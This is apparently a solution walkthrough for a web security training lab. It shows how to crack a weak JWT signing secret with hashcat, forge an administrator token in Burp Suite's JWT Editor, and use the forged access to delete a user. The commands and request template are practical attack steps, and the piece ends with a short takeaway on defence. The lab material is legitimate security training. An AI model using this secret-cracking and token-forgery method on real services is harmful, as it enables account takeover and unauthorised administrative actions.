
**Solution:**

1. Load **JWT Editor** from the BApp Store in Burp Suite. Log in, send `GET /my-account` to **Repeater**, change the path to `/admin`, and confirm access is blocked.
2. Copy the JWT and run `hashcat` (use `--show` on repeat runs to display prior results):

```bash
hashcat -a 0 -m 16500 <YOUR-JWT> /path/to/jwt.secrets.list

```

Expected cracked secret: `secret1`.
3. Base64-encode `secret1` in **Burp Decoder**. Open **JWT Editor Keys** → **New Symmetric Key** → **Generate** (key size updates automatically), set `k` to the Base64 value, and click **OK**.
4. In Repeater's **JSON Web Token** tab on `GET /admin`, keep `alg` as `HS256` (switching to `RS256` fails on the admin endpoint), update `sub` to `administrator`, click **Sign**, select the JWK key with **Don't modify header** checked, and click **OK**:

```http
GET /admin HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=<header>.<modified-payload>.<signature>

```

5. Send the request to verify admin access, copy the delete URL for `carlos` (`/admin/delete?username=carlos`), and send that request to complete the lab.

> **Key Takeaway:** Enforce strong symmetric secrets (or explicit algorithm allowlists) and reject mismatched or weak signing parameters.

---